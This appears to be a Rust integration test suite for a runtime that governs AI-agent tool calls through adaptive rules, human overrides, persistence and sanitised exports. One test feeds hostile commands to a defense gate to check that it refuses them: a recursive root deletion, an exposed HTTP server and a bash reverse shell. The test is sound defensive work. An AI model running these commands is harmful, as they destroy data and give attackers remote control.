use aor::mem::{MemArtifacts, MemStore};
use aor::{
    AuxiliaryReviewOutcome, DeactivationReason, Event, EventKind, GovernanceConfig,
    RuleEffectivenessMetrics, RuleLifecycle, RuntimeAction, RuntimeDirective, RuntimeRuleRecord,
    RuntimeRuleSet, TrajectorySignal, TrajectorySignalKind, Verdict, WorkspacePrior,
};
use aor_runtime::Runtime;
use aor_store::SqliteStore;
use serde_json::{json, Value};

fn memory() -> Runtime {
    Runtime::new(Box::new(MemStore::new()), Box::new(MemArtifacts::new()))
}
fn sqlite(path: &std::path::Path) -> Runtime {
    Runtime::new(
        Box::new(SqliteStore::open(path).unwrap()),
        Box::new(MemArtifacts::new()),
    )
}
fn rule(id: &str, signal: &str) -> Value {
    json!({"id":id,"title":"Check {{subject}}","signal":signal,"action":{"kind":"EmitAdvisory","template":"{{rule_id}} {{signal}} {{subject}} {{fingerprint}} {{hits}} {{turn_seq}}"}})
}
fn load(rt: &Runtime, rules: Vec<Value>) {
    assert_eq!(
        rt.load_rules_str(&json!({"rules":rules}).to_string(), false)
            .unwrap(),
        rules.len()
    );
}
fn entry(rt: &Runtime, id: &str) -> RuntimeRuleRecord {
    rt.list_rules(None)
        .unwrap()
        .into_iter()
        .find(|r| r.spec.id == id)
        .unwrap()
}
fn tool(turn: u64) -> TrajectorySignal {
    TrajectorySignal {
        workspace_scope: "ws".into(),
        session_key: "s".into(),
        turn_seq: turn,
        kind: TrajectorySignalKind::ToolExecuted,
        subject: Some("read".into()),
        fingerprint: Some("f".into()),
        idle_ms: None,
        detail: json!({"metadata":{"target":"local"}}),
        ts_ms: 100 * turn,
    }
}
fn dispatch(rt: &Runtime, kind: EventKind, detail: Value) -> Vec<RuntimeDirective> {
    let findings = rt.dispatch(&Event::new(kind, detail)).unwrap();
    assert!(!Verdict::of(&findings).refused());
    assert!(!findings.iter().any(
        |f| f.code.as_deref() == Some("rules.input_error") || f.message.contains("gate_failed")
    ));
    findings
        .into_iter()
        .filter_map(|f| f.directive.map(|d| *d))
        .collect()
}

#[test]
fn parse_validate_and_reload_atomically() {
    let toml = r#"[[rule]]
id = "read"
title = "Check reads"
signal = "tool-executed"
origin = "Adaptive"
[rule.action]
kind = "emit_advisory"
template = "First"
"#;
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("rules.toml");
    std::fs::write(&path, toml).unwrap();
    let rt = memory();
    assert_eq!(rt.reload_rules_from_path(&path, false).unwrap(), 1);
    let parsed = RuntimeRuleSet::parse_toml(&toml.replace("rule", "rules")).unwrap();
    assert_eq!(parsed.rules[0], entry(&rt, "read").spec);
    rt.observe_signal(&tool(1)).unwrap();
    let r = rule("read", "ToolExecuted");
    load(&rt, vec![r.clone()]);
    assert_eq!(entry(&rt, "read").metrics.observations, 1);
    let mut clone = r.clone();
    clone["workspace_scope"] = json!("");
    assert!(rt
        .load_rules_str(&json!({"rules":[r,clone]}).to_string(), false)
        .is_err());
    for bad in [
        json!({"id":""}),
        json!({"id":"not valid"}),
        json!({"id":"x".repeat(129)}),
        json!({"threshold":{"min_hits":0}}),
        json!({"matcher":{"typo":1}}),
    ] {
        let mut spec = r.clone();
        spec.as_object_mut()
            .unwrap()
            .extend(bad.as_object().unwrap().clone());
        assert!(RuntimeRuleSet::parse_json(&json!({"rules":[spec]}).to_string()).is_err());
    }
    assert_eq!(entry(&rt, "read").metrics.observations, 1);
}

#[test]
fn windows_cooldowns_filters_and_session_scope_isolation() {
    let rt = memory();
    let mut r = rule("r", "tool_executed");
    r["matcher"] = json!({"tool_names":["read"],"metadata_equals":{"target":"local"}});
    r["threshold"] =
        json!({"min_hits":2,"window_ms":150,"window_turns":2,"cooldown_ms":200,"cooldown_turns":2});
    load(&rt, vec![r]);
    for s in [
        tool(1),
        TrajectorySignal {
            subject: Some("write".into()),
            ..tool(2)
        },
        tool(3),
        TrajectorySignal {
            workspace_scope: "b".into(),
            ..tool(4)
        },
        TrajectorySignal {
            session_key: "other".into(),
            ..tool(4)
        },
    ] {
        assert!(rt.observe_signal(&s).unwrap().is_empty());
    }
    let one = rt.observe_signal(&tool(4)).unwrap();
    assert_eq!(
        one[0].action,
        RuntimeAction::EmitAdvisory {
            template: "r tool_executed read f 2 4".into()
        }
    );
    assert!(rt.observe_signal(&tool(5)).unwrap().is_empty());
    let two = rt.observe_signal(&tool(6)).unwrap();
    assert!(matches!(
        two[0].action,
        RuntimeAction::RequestAuxiliaryReview {
            include_trajectory_tail: true,
            include_structural_index: true,
            ..
        }
    ));
    assert!(two[0]
        .trajectory_tail
        .iter()
        .all(|s| s.workspace_scope == "ws" && s.session_key == "s"));
}

#[test]
fn sqlite_strikes_tail_dispute_and_suspension_never_refuse() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("runtime.db");
    let rt = sqlite(&path);
    let mut r = rule("r", "tool_executed");
    r["threshold"] = json!({"min_hits":2});
    r["action"] = json!({"kind":"EscalateHumanDecision","summary":"Need input"});
    load(&rt, vec![r]);
    drop(rt);
    for trace in ["dispute", "persist"] {
        let call = |n| {
            dispatch(
                &sqlite(&path),
                EventKind::ToolCall,
                json!({"tool":"read","trace_id":trace,"turn_seq":n,"password":"test-canary"}),
            )
        };
        assert!(call(1).is_empty());
        let first = call(2);
        assert!(matches!(
            first[0].action,
            RuntimeAction::EmitAdvisory { .. }
        ));
        let second = call(3);
        assert!(matches!(
            second[0].action,
            RuntimeAction::RequestAuxiliaryReview {
                include_structural_index: true,
                ..
            }
        ));
        assert_eq!(second[0].trajectory_tail.len(), 3);
        assert!(!serde_json::to_string(&second)
            .unwrap()
            .contains("test-canary"));
        let end = if trace == "dispute" {
            dispatch(
                &sqlite(&path),
                EventKind::ToolCall,
                json!({"trace_id":trace,"rule_feedback":{"kind":"auxiliary_review","rule_id":"r","outcome":{"kind":"disputed","summary":"review differs"}}}),
            )
        } else {
            call(4)
        };
        assert!(matches!(
            end[0].action,
            RuntimeAction::EscalateHumanDecision { .. }
        ));
        assert_eq!(end[0].host_target_state.as_deref(), Some("suspended"));
        assert!(call(5).is_empty());
    }
    assert!(!String::from_utf8_lossy(&std::fs::read(path).unwrap()).contains("test-canary"));
}

#[test]
fn next_turn_resolution_promotion_override_reopen_and_revive() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("runtime.db");
    let rt = sqlite(&path).with_governance(GovernanceConfig {
        promotion_min_advisories: 1,
        ..Default::default()
    });
    let adaptive = rule("a", "tool_executed");
    let mut pinned = rule("p", "tool_executed");
    pinned["origin"] = json!("Pinned");
    load(&rt, vec![adaptive.clone(), pinned]);
    assert_eq!(entry(&rt, "a").lifecycle, RuleLifecycle::Trial);
    rt.observe_signal(&tool(1)).unwrap();
    dispatch(
        &rt,
        EventKind::Verify,
        json!({"result":"pass","command":"test","trace":"s","workspace_scope":"ws","turn_seq":2}),
    );
    rt.record_turn_resolution("ws", "s", true).unwrap();
    let a = entry(&rt, "a");
    assert_eq!(a.lifecycle, RuleLifecycle::Active);
    assert_eq!(a.metrics.resolved_next_turn, 1);
    assert_eq!(a.metrics.utility_ema, 1.0);
    assert_eq!(a.metrics.eval_count, 1);
    assert_eq!(
        a.metrics.eval_latency_mean_us,
        a.metrics.last_eval_latency_us as f64
    );
    assert!(rt
        .observe_signal(&tool(3))
        .unwrap()
        .iter()
        .all(|d| d.strikes == 1));
    for id in ["a", "p"] {
        rt.record_human_override("ws", id).unwrap();
    }
    assert_eq!(entry(&rt, "a").lifecycle, RuleLifecycle::Retired);
    drop(rt);
    let rt = sqlite(&path);
    load(&rt, vec![adaptive.clone()]);
    let retired = entry(&rt, "a");
    assert_eq!(retired.lifecycle, RuleLifecycle::Retired);
    assert_eq!(
        retired.deactivation_reason,
        Some(DeactivationReason::HumanOverride)
    );
    assert_eq!(retired.metrics.human_overrides, 1);
    assert_eq!(entry(&rt, "p").lifecycle, RuleLifecycle::Pinned);
    assert_eq!(rt.observe_signal(&tool(4)).unwrap().len(), 1);
    rt.load_rules_str(&json!({"rules":[adaptive]}).to_string(), true)
        .unwrap();
    assert_eq!(entry(&rt, "a").lifecycle, RuleLifecycle::Trial);
    assert_eq!(entry(&rt, "a").metrics.eval_count, 2);
}

#[test]
fn welford_and_ema_track_variation() {
    let mut m = RuleEffectivenessMetrics::default();
    for us in [10, 20, 30] {
        m.record_eval_latency_us(us);
    }
    assert_eq!(m.eval_latency_mean_us, 20.);
    assert_eq!(m.eval_latency_m2_us, 200.);
    assert!((m.eval_latency_ema_us - 15.6).abs() < 1e-8);
    m.record_utility(-1.);
    m.record_utility(1.);
    assert_eq!(m.utility_m2, 2.);
    assert!((m.utility_ema + 0.6).abs() < 1e-8);
}

#[test]
fn immediate_governance_in_sqlite() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("runtime.db");
    let rt = sqlite(&path).with_governance(GovernanceConfig {
        min_utility_samples: 1,
        false_positive_min_samples: 1,
        stale_window_ms: 10000,
        ..Default::default()
    });
    load(
        &rt,
        vec![
            rule("negative", "tool_executed"),
            rule("fp", "tool_executed"),
            rule("old", "idle_silence"),
        ],
    );
    rt.observe_signal(&tool(1)).unwrap();
    rt.record_false_positive("ws", "fp").unwrap();
    rt.record_turn_resolution("ws", "s", false).unwrap();
    assert_eq!(rt.governor().sweep_stale_rules(u64::MAX).unwrap(), 1);
    drop(rt);
    let rt = sqlite(&path);
    for (id, lifecycle, reason) in [
        (
            "negative",
            RuleLifecycle::Suppressed,
            DeactivationReason::NegativeMarginalUtility,
        ),
        (
            "fp",
            RuleLifecycle::Retired,
            DeactivationReason::FalsePositiveRateBreach,
        ),
        (
            "old",
            RuleLifecycle::Suppressed,
            DeactivationReason::StaleWindow,
        ),
    ] {
        let r = entry(&rt, id);
        assert_eq!(r.lifecycle, lifecycle);
        assert_eq!(r.deactivation_reason, Some(reason));
    }
    let rt = memory().with_governance(GovernanceConfig {
        stale_window_ms: 0,
        ..Default::default()
    });
    load(&rt, vec![rule("sweep", "idle_silence")]);
    rt.sweep().unwrap();
    assert_eq!(entry(&rt, "sweep").lifecycle, RuleLifecycle::Suppressed);
    load(&rt, vec![rule("pre", "tool_executed")]);
    assert!(rt.observe_signal(&tool(1)).unwrap().is_empty());
    assert_eq!(
        entry(&rt, "pre").deactivation_reason,
        Some(DeactivationReason::StaleWindow)
    );
}

#[test]
fn sanitized_bundle_covers_nested_keys_scopes_and_digest() {
    let rt = memory();
    let mut r = rule("portable", "tool_executed");
    r["workspace_scope"] = json!("/Users/canary/my project");
    r["title"] = json!("check C:\\canary\\project");
    r["action"]["template"] = json!("open /var/canary or ~/canary");
    load(&rt, vec![r]);
    rt.upsert_prior(&WorkspacePrior {
        workspace_scope: "/Users/canary/my project".into(),
        key: "/tmp/canary".into(),
        value: json!({"token":"canary","/home/canary":1,"extra":["Bearer canary","~/canary"]}),
    })
    .unwrap();
    let mut bundle = rt.export_sanitized_bundle().unwrap();
    let bytes = serde_json::to_string(&bundle).unwrap();
    assert!(!bytes.contains("canary") && !bytes.contains("token") && !bytes.contains(['/', '\\']));
    let scope = bundle.rules[0].spec.scope();
    assert_eq!(scope.len(), 22);
    assert!(scope.starts_with("scope:"));
    assert_eq!(scope, bundle.priors[0].workspace_scope);
    let target = sqlite(std::path::Path::new(":memory:"));
    let report = target
        .import_sanitized_bundle(&serde_json::from_str(&bytes).unwrap())
        .unwrap();
    assert_eq!((report.rules_imported, report.priors_imported), (1, 1));
    assert_eq!(target.export_sanitized_bundle().unwrap(), bundle);
    bundle.rules[0].spec.title = "edited".into();
    assert!(target.import_sanitized_bundle(&bundle).is_err());
}

#[test]
fn gate_signals_feedback_and_explicit_creation_are_routed_once() {
    let rt = memory();
    let mut creation = rule("create", "ModuleOrSchemaCreated");
    creation["matcher"] = json!({"artifact_kinds":["schema","table"]});
    let mut idle = rule("idle", "idle-silence");
    idle["matcher"] = json!({"min_idle_ms":100});
    load(
        &rt,
        vec![
            creation,
            idle,
            rule("failed", "verification_failed"),
            rule("repeat", "repeated_failure_fingerprint"),
        ],
    );
    let d = dispatch(
        &rt,
        EventKind::ToolCall,
        json!({"tool":"create_table","idle_ms":100,"trajectory_signal":{"kind":"module_or_schema_created","detail":{"artifact_kind":"table"}}}),
    );
    assert_eq!(d.len(), 2);
    assert_eq!(entry(&rt, "create").metrics.eval_count, 1);
    assert_eq!(
        dispatch(&rt, EventKind::Dispatch, json!({"schema_created":true})).len(),
        1
    );
    // Idle rules do not own the repeated-tool signal.
    assert_static_wait(&rt, json!({"tool":"poll", "idle_ms":100}), true);
    let failure = |f: &str| {
        dispatch(
            &rt,
            EventKind::Verify,
            json!({"trace":"test","command":"check","result":"fail","fingerprint":f}),
        )
    };
    assert_eq!(failure("a").len(), 1);
    assert_eq!(failure("b").len(), 1);
    let repeated = failure("b");
    assert!(repeated.iter().any(|d| d.rule_id == "repeat"));
    assert_eq!(entry(&rt, "failed").metrics.observations, 3);
    dispatch(
        &rt,
        EventKind::ToolCall,
        json!({"rule_feedback":{"kind":"human_override","rule_id":"idle"}}),
    );
    assert_eq!(entry(&rt, "idle").lifecycle, RuleLifecycle::Retired);
}

#[test]
fn review_first_and_dismissal() {
    let rt = memory();
    let mut r = rule("r", "tool_executed");
    r["action"] = json!({"kind":"RequestAuxiliaryReview","focus":"review","include_trajectory_tail":false,"include_structural_index":false});
    load(&rt, vec![r]);
    let first = rt.observe_signal(&tool(1)).unwrap();
    assert!(matches!(
        first[0].action,
        RuntimeAction::RequestAuxiliaryReview { .. }
    ));
    assert!(first[0].trajectory_tail.is_empty());
    rt.record_auxiliary_review(
        "ws",
        "s",
        "r",
        AuxiliaryReviewOutcome::DismissedFalsePositive,
    )
    .unwrap();
    assert_eq!(entry(&rt, "r").metrics.false_positives, 1);
    assert_eq!(rt.observe_signal(&tool(2)).unwrap()[0].strikes, 1);
}

#[test]
fn only_defense_refuses_even_with_invalid_rule_input() {
    let rt = memory();
    for command in [
        "sudo rm -rf /",
        "python -m http.server --bind 0.0.0.0",
        "bash -i >& /dev/tcp/host/80 0>&1",
    ] {
        let findings = rt
            .dispatch(&Event::new(
                EventKind::ToolCall,
                json!({"command":command,"trajectory_signal":{"kind":"bad"}}),
            ))
            .unwrap();
        assert!(Verdict::of(&findings).refused());
        assert!(findings
            .iter()
            .any(|f| f.gate == "defense" && Verdict::of(std::slice::from_ref(f)).refused()));
        assert!(findings
            .iter()
            .filter(|f| f.gate != "defense")
            .all(|f| !Verdict::of(std::slice::from_ref(f)).refused()));
    }
}

#[test]
fn late_resolution_resets_without_credit_and_old_feedback_is_ignored() {
    let rt = memory();
    load(&rt, vec![rule("r", "tool_executed")]);
    rt.observe_signal(&tool(4)).unwrap();
    let pass = |n| {
        dispatch(
            &rt,
            EventKind::Verify,
            json!({"trace":"s","workspace_scope":"ws","turn_seq":n,"command":"check","result":"pass"}),
        )
    };
    pass(2);
    assert_eq!(rt.store().session_strikes("ws", "s").unwrap()[0].strikes, 1);
    pass(8);
    assert_eq!(rt.store().session_strikes("ws", "s").unwrap()[0].strikes, 0);
    assert_eq!(entry(&rt, "r").metrics.resolved_next_turn, 0);
    assert_eq!(entry(&rt, "r").metrics.utility_samples, 0);
    rt.observe_signal(&tool(9)).unwrap();
    pass(10);
    assert_eq!(entry(&rt, "r").metrics.resolved_next_turn, 1);
}

#[test]
fn independent_connections_serialize_observations_and_override() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("runtime.db");
    let rt = sqlite(&path);
    let spec = rule("r", "tool_executed");
    load(&rt, vec![spec.clone()]);
    std::thread::scope(|scope| {
        for _ in 0..4 {
            scope.spawn(|| {
                let worker = sqlite(&path);
                for n in 1..=10 {
                    worker.observe_signal(&tool(n)).unwrap();
                }
            });
        }
    });
    assert_eq!(entry(&rt, "r").metrics.eval_count, 40);
    assert_eq!(rt.store().trajectory_tail("ws", "s", 50).unwrap().len(), 40);
    std::thread::scope(|scope| {
        scope.spawn(|| sqlite(&path).record_human_override("ws", "r").unwrap());
        scope.spawn(|| load(&sqlite(&path), vec![spec]));
    });
    let r = entry(&rt, "r");
    assert_eq!(r.lifecycle, RuleLifecycle::Retired);
    assert_eq!(r.metrics.human_overrides, 1);
    assert_eq!(r.metrics.eval_count, 40);
}

fn assert_static_wait(rt: &Runtime, detail: Value, expected: bool) {
    for n in 1..=5 {
        let findings = rt
            .dispatch(&Event::new(EventKind::ToolCall, detail.clone()))
            .unwrap();
        assert!(!Verdict::of(&findings).refused());
        let warned = findings
            .iter()
            .any(|f| f.gate == "wait" && f.message.contains("5x/10min"));
        assert_eq!(warned, expected && n == 5, "call {n}: {findings:?}");
    }
}

#[test]
fn only_live_matching_tool_rules_take_over_static_wait() {
    for explicit in [false, true] {
        let rt = memory();
        let mut spec = rule("poll", "tool_executed");
        spec["matcher"] = json!({"tool_names":["poll"]});
        spec["threshold"] = json!({"min_hits":10});
        load(&rt, vec![spec]);
        let mut detail = json!({"tool":"poll"});
        if explicit {
            detail["trajectory_signal"] = json!({"kind":"tool_executed","subject":"poll"});
        }
        assert_static_wait(&rt, detail.clone(), false);
        assert_static_wait(&rt, json!({"tool":"read"}), true);
        rt.record_human_override("", "poll").unwrap();
        assert_eq!(
            entry(&rt, "poll").deactivation_reason,
            Some(DeactivationReason::HumanOverride)
        );
        assert_static_wait(&rt, detail, true);
    }
}

#[test]
fn wait_rule_expiring_on_first_call_does_not_skip_that_call() {
    let rt = memory().with_governance(GovernanceConfig {
        stale_window_ms: 0,
        ..Default::default()
    });
    load(&rt, vec![rule("poll", "tool_executed")]);
    assert_static_wait(&rt, json!({"tool":"poll"}), true);
    assert_eq!(entry(&rt, "poll").lifecycle, RuleLifecycle::Suppressed);
}
